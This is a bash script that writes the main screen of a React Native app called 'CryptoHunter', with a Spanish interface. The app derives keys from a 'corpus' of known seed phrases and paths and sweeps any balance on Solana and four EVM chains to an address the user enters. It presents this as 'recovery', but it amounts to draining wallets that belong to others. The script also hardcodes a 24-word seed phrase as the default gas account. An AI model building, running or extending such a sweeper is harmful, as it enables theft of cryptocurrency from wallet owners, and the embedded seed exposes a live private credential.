#!/usr/bin/env bash
set -euo pipefail

cat > App.js <<'X'
import React, { useState, useRef, useCallback } from 'react';
import {
  SafeAreaView, View, Text, TextInput, TouchableOpacity, ScrollView,
  StyleSheet, ActivityIndicator, Alert, NativeModules, PermissionsAndroid, Platform,
} from 'react-native';
import { CHAINS, ORDER, corpus, dEvm, dSol, sweep, rpc, fmt, refreshPrices } from './src/core';

const N = NativeModules.Notifier;
const ACC = { SOL:'#14f195', BASE:'#0052ff', POL:'#8247e5', ARB:'#28a0f0', BNB:'#f3ba2f' };
const C = { bg:'#050505', p:'#0c0c0e', bd:'#1c1c20', tx:'#e6e6e8', dim:'#5f5f68',
  blue:'#3d8bff', red:'#ff3b47', green:'#22d36b', bright:'#5cff9d' };
const GAS_PATH = "m/44'/501'/0'/0'";
const GAS_SEED = 'budget cycle roof toy core few draw security brass upper mutual quarter social scrap fever vocal tilt shy kitten jacket profit result tape broccoli';
let ID = 0;

const EVM_RE = /^0x[0-9a-fA-F]{40}$/;
const SOL_RE = /^[1-9A-HJ-NP-Za-km-z]{32,44}$/;

export default function App() {
  const [destEvm, setDestEvm] = useState('');
  const [destSol, setDestSol] = useState('');
  const [gasSol, setGasSol] = useState(GAS_SEED);
  const [logs, setLogs] = useState([]);
  const [run, setRun] = useState(false);
  const [active, setActive] = useState(null);
  const [prog, setProg] = useState('');
  const [tot, setTot] = useState({ usd: 0, n: 0 });
  const stop = useRef(false);
  const runRef = useRef(false);
  const totRef = useRef({ usd: 0, n: 0 });
  const notified = useRef(false);
  const ref = useRef(null);

  const push = useCallback((k, m) => {
    const ts = new Date().toTimeString().slice(0, 8);
    setLogs((l) => [...l.slice(-500), { id: ++ID, ts, k, m }]);
  }, []);
  const log = { info:(m)=>push('i',m), blue:(m)=>push('i',m), red:(m)=>push('r',m),
    green:(m)=>push('g',m), bright:(m)=>push('b',m) };

  const destDe = (c) => (c.kind === 'evm' ? destEvm.trim() : destSol.trim());
  const destOk = (c) => (c.kind === 'evm' ? EVM_RE.test(destEvm.trim()) : SOL_RE.test(destSol.trim()));

  const gasKey = () => {
    if (!gasSol.trim()) throw new Error('falta la semilla de la cuenta de gas');
    return dSol(gasSol.trim(), GAS_PATH);
  };

  const limpiar = () => {
    if (runRef.current) return Alert.alert('Ciclo en curso', 'Pulsá STOP primero.');
    setLogs([]); setTot({ usd: 0, n: 0 }); totRef.current = { usd: 0, n: 0 }; notified.current = false;
    push('b', 'CONSOLA LIMPIA · la plata ya enviada está en tu wallet');
  };

  const verify = async () => {
    if (runRef.current) return;
    const evm = destEvm.trim();
    const sol = destSol.trim();
    const evmOk = EVM_RE.test(evm);
    const solOk = SOL_RE.test(sol);
    if (!evmOk && !solOk) return Alert.alert('Destino inválido', 'Pegá tu dirección 0x… y/o tu dirección base58 de Phantom.');

    runRef.current = true; setRun(true); setActive(null); setProg('');
    log.blue('═══ VERIFICANDO DESTINOS ═══');
    if (evmOk) log.blue(`EVM: ${evm}`);
    if (solOk) log.blue(`SOL: ${sol}`);
    for (const k of ORDER) {
      const c = CHAINS[k];
      if (c.kind === 'evm' && !evmOk) continue;
      if (c.kind === 'sol' && !solOk) continue;
      try {
        if (c.kind === 'evm') {
          const b = BigInt(await rpc(c, 'eth_getBalance', [evm, 'latest']));
          log[b > 0n ? 'green' : 'red'](`${c.label}: ${fmt(b, 18)} ${c.sym}${b > 0n ? ' · ya tiene saldo' : ''}`);
        } else {
          const r = await rpc(c, 'getBalance', [sol, { commitment: 'confirmed' }]);
          const l = BigInt(r?.value ?? 0);
          log[l > 0n ? 'green' : 'red'](`${c.label}: ${fmt(l, 9)} SOL${l > 0n ? ' · ya tiene saldo' : ''}`);
          try {
            const g = gasKey();
            log.blue(`cuenta de gas derivada: ${g.address}`);
            if (g.address !== sol) log.red('la semilla NO corresponde a tu dirección de destino');
            const gr = await rpc(c, 'getBalance', [g.address, { commitment: 'confirmed' }]);
            const gl = BigInt(gr?.value ?? 0);
            log[gl >= 100000n ? 'green' : 'red'](`gas disponible: ${fmt(gl, 9)} SOL${gl >= 100000n ? '' : ' · recargá'}`);
          } catch (e) { log.red(`gas: ${String(e.message).slice(0, 60)}`); }
        }
      } catch (e) { log.red(`${c.label}: ${String(e.message).slice(0, 40)}`); }
    }
    log.blue('═══ FIN VERIFICACIÓN ═══');
    runRef.current = false; setRun(false);
  };

  const scan = async (key, encadenado = false) => {
    if (runRef.current) return;
    const c = CHAINS[key];
    const t = destDe(c);
    if (!destOk(c)) {
      if (encadenado) return;
      return Alert.alert('Destino inválido', c.kind === 'evm'
        ? 'Pegá tu dirección 0x… de 42 caracteres (MetaMask, Rabby o cualquier wallet EVM).'
        : 'Solana necesita una dirección base58 de Phantom (32 a 44 caracteres).');
    }
    if (!encadenado) {
      stop.current = false; notified.current = false;
      setLogs([]); totRef.current = { usd: 0, n: 0 }; setTot({ usd: 0, n: 0 });
    }
    runRef.current = true; setRun(true); setActive(key); setProg('');

    let gas = null;
    if (c.kind === 'sol') {
      try { gas = gasKey(); }
      catch (e) {
        runRef.current = false; setRun(false); setActive(null);
        return Alert.alert('Falta la cuenta de gas', 'Pegá la frase de 12 o 24 palabras de la cuenta que paga las fees.');
      }
    }

    try {
      if (NativeModules.Notifier && Number(Platform.Version) >= 33) {
        await PermissionsAndroid.request(PermissionsAndroid.PERMISSIONS.POST_NOTIFICATIONS);
      }
    } catch (_) {}

    log.blue(`═══ CRYPTOHUNTER · ${c.label} ═══`);
    log.blue(`destino: ${t}`);
    if (gas) {
      log.blue(`pagador de gas: ${gas.address}`);
      if (gas.address !== t) log.red('ojo: esa semilla NO es la de tu dirección de destino');
    }
    log.blue('BARRIDO DIRECTO A TU WALLET · sin pila intermedia');
    log.blue((await refreshPrices()) ? 'PRECIOS EN VIVO · CoinGecko' : 'PRECIOS FIJOS · CoinGecko no responde');

    const list = corpus(c.kind);
    log.blue(`CORPUS CARGADO · ${list.length} rutas conocidas`);
    let n = 0, hits = 0;

    for (const e of list) {
      if (stop.current) break;
      let src;
      try { src = c.kind === 'evm' ? dEvm(e.s, e.p) : dSol(e.s, e.p); }
      catch (err) { log.red(`derivación ${e.p} · ${String(err.message).slice(0, 40)}`); n++; continue; }

      setProg(`${n + 1}/${list.length}`);
      log.blue(`→ ${src.address} · ${e.p}`);
      try {
        const r = await sweep(c, src, t, log, gas);
        if (r) {
          hits++;
          totRef.current = { usd: totRef.current.usd + r.usd, n: totRef.current.n + 1 };
          setTot({ ...totRef.current });
          log.green(`ENVIADO A TU WALLET · ${r.amount} ${c.sym}`);
          if (totRef.current.usd >= 5 && !notified.current) {
            notified.current = true;
            try { N?.show('CryptoHunter', `Recuperado $${totRef.current.usd.toFixed(2)}. Ya está en tu wallet.`); } catch (_) {}
          }
        }
      } catch (err) { log.red(String(err.message).slice(0, 140)); }
      n++;
      if (n % 8 === 0) await new Promise((r) => setTimeout(r, 0));
    }

    log.blue(`${stop.current ? 'HILO CANCELADO' : 'CICLO COMPLETO'} · ${n} auditadas · ${hits} enviada(s)`);
    runRef.current = false; setRun(false); setActive(null); setProg('');
    if (!encadenado) try { N?.show('CryptoHunter', `Ciclo finalizado · ${hits} envío(s) directos.`); } catch (_) {}
  };

  const recuperarTodo = async () => {
    if (runRef.current) return;
    const keys = ORDER.filter((k) => destOk(CHAINS[k]));
    if (!keys.length) return Alert.alert('Falta destino', 'Pegá tu dirección EVM (0x…) y/o tu dirección Solana (base58).');
    stop.current = false; notified.current = false;
    setLogs([]); totRef.current = { usd: 0, n: 0 }; setTot({ usd: 0, n: 0 });
    log.blue(`═══ RECUPERACIÓN COMPLETA · ${keys.map((k) => CHAINS[k].label).join(' · ')} ═══`);
    for (const k of keys) {
      if (stop.current) break;
      await scan(k, true);
    }
    log.blue('═══ RECUPERACIÓN FINALIZADA · revisá los hashes en el explorer ═══');
    try { N?.show('CryptoHunter', 'Recuperación finalizada.'); } catch (_) {}
  };

  const halt = () => {
    if (!runRef.current) return;
    stop.current = true;
    log.red('STOP · cortando al terminar la dirección actual');
  };

  return (
    <SafeAreaView style={s.root}>
      <View style={s.hd}>
        <View>
          <Text style={s.brand}>CRYPTO<Text style={{ color: C.blue }}>HUNTER</Text></Text>
          <Text style={s.sub}>{run ? (prog ? `AUDITANDO ${prog}` : 'AUDITANDO…') : 'EN ESPERA'}</Text>
        </View>
        <View style={{ alignItems: 'flex-end' }}>
          <Text style={s.lb}>RECUPERADO</Text>
          <Text style={s.usd}>${tot.usd.toFixed(4)}</Text>
          <Text style={s.cn}>{tot.n} envío(s) directos</Text>
        </View>
      </View>

      <View style={{ padding: 12 }}>
        <Text style={s.tag}>TU DIRECCIÓN EVM (Base · Polygon · Arbitrum · BNB)</Text>
        <TextInput style={s.inp} placeholder="0x… MetaMask / Rabby"
          placeholderTextColor={C.dim} autoCapitalize="none" autoCorrect={false}
          value={destEvm} onChangeText={setDestEvm} editable={!run} />
        <Text style={[s.tag, { marginTop: 8 }]}>TU DIRECCIÓN SOLANA (Phantom)</Text>
        <TextInput style={s.inp} placeholder="base58 de Phantom"
          placeholderTextColor={C.dim} autoCapitalize="none" autoCorrect={false}
          value={destSol} onChangeText={setDestSol} editable={!run} />
        <Text style={[s.tag, { marginTop: 8 }]}>SEMILLA DE LA CUENTA DE GAS (12 o 24 palabras)</Text>
        <TextInput style={[s.inp, { height: 62 }]} placeholder="palabra palabra palabra…"
          placeholderTextColor={C.dim} autoCapitalize="none" autoCorrect={false}
          multiline value={gasSol} onChangeText={setGasSol} editable={!run} />
        <TouchableOpacity onPress={verify} disabled={run} style={s.vf}>
          <Text style={s.vfT}>VERIFICAR DESTINOS</Text>
        </TouchableOpacity>
      </View>

      <View style={s.grid}>
        {ORDER.map((k) => (
          <TouchableOpacity key={k} disabled={run || !destOk(CHAINS[k])} onPress={() => scan(k)}
            style={[s.coin, !destOk(CHAINS[k]) && { opacity: 0.35 },
              active === k && run && { borderColor: ACC[CHAINS[k].label] }]}>
            <View style={[s.ring, { borderColor: ACC[CHAINS[k].label] }]}>
              <Text style={[s.ringT, { color: ACC[CHAINS[k].label] }]}>{CHAINS[k].label}</Text>
            </View>
          </TouchableOpacity>
        ))}
      </View>

      {run ? <ActivityIndicator color={C.blue} style={{ marginVertical: 6 }} /> : null}

      <ScrollView ref={ref} style={s.con} contentContainerStyle={{ paddingBottom: 20 }}
        keyboardShouldPersistTaps="handled"
        onContentSizeChange={() => ref.current?.scrollToEnd({ animated: false })}>
        {logs.map((l) => (
          <View key={l.id} style={{ flexDirection: 'row', marginBottom: 2 }}>
            <Text style={s.ts}>{l.ts}</Text>
            <Text selectable style={[s.msg, { color: l.k === 'i' ? C.blue : l.k === 'r' ? C.red :
              l.k === 'g' ? C.green : C.bright }]}>{l.m}</Text>
          </View>
        ))}
      </ScrollView>

      <View style={s.ft}>
        <TouchableOpacity style={[s.btn, { backgroundColor: C.green }]} onPress={recuperarTodo} disabled={run}>
          <Text style={s.btnT}>RECUPERAR TODO</Text>
        </TouchableOpacity>
        <TouchableOpacity style={[s.btn, { backgroundColor: C.red }]} onPress={halt}>
          <Text style={s.btnT}>STOP</Text>
        </TouchableOpacity>
        <TouchableOpacity style={[s.btn, { backgroundColor: '#2a2a30' }]} onPress={limpiar}>
          <Text style={[s.btnT, { color: C.tx }]}>LIMPIAR</Text>
        </TouchableOpacity>
      </View>
    </SafeAreaView>
  );
}

const s = StyleSheet.create({
  root: { flex: 1, backgroundColor: C.bg },
  hd: { flexDirection: 'row', justifyContent: 'space-between', alignItems: 'center',
    padding: 14, borderBottomWidth: 1, borderColor: C.bd },
  brand: { color: '#fff', fontSize: 19, fontWeight: '900', letterSpacing: 1.5 },
  sub: { color: C.dim, fontSize: 8, letterSpacing: 2, marginTop: 2 },
  lb: { color: C.dim, fontSize: 8, letterSpacing: 2 },
  usd: { color: C.bright, fontSize: 21, fontWeight: '700', fontFamily: 'monospace' },
  cn: { color: C.dim, fontSize: 9 },
  tag: { color: C.dim, fontSize: 8, letterSpacing: 1, marginBottom: 3 },
  inp: { backgroundColor: '#000', borderWidth: 1, borderColor: C.bd, borderRadius: 8,
    color: C.tx, padding: 10, fontSize: 11, fontFamily: 'monospace' },
  vf: { marginTop: 6, borderWidth: 1, borderColor: C.bd, borderRadius: 6, paddingVertical: 7,
    alignItems: 'center', backgroundColor: C.p },
  vfT: { color: C.blue, fontSize: 9, letterSpacing: 1, fontWeight: '700' },
  grid: { flexDirection: 'row', gap: 6, paddingHorizontal: 12 },
  coin: { flex: 1, alignItems: 'center', paddingVertical: 8, borderWidth: 1,
    borderColor: C.bd, borderRadius: 10, backgroundColor: C.p },
  ring: { width: 38, height: 38, borderRadius: 19, borderWidth: 2,
    alignItems: 'center', justifyContent: 'center' },
  ringT: { fontSize: 9, fontWeight: '900' },
  con: { flex: 1, backgroundColor: '#000', borderTopWidth: 1, borderColor: C.bd,
    borderBottomWidth: 1, padding: 8, marginTop: 8 },
  ts: { color: '#2e2e36', fontSize: 9, marginRight: 6, marginTop: 2 },
  msg: { fontSize: 10, flex: 1 },
  ft: { flexDirection: 'row', gap: 8, padding: 12, borderTopWidth: 1, borderColor: C.bd },
  btn: { flex: 1, borderRadius: 8, paddingVertical: 14, alignItems: 'center' },
  btnT: { color: '#000', fontWeight: '900', fontSize: 11, letterSpacing: 1 },
});
X

echo "  ok: 03-app-a"
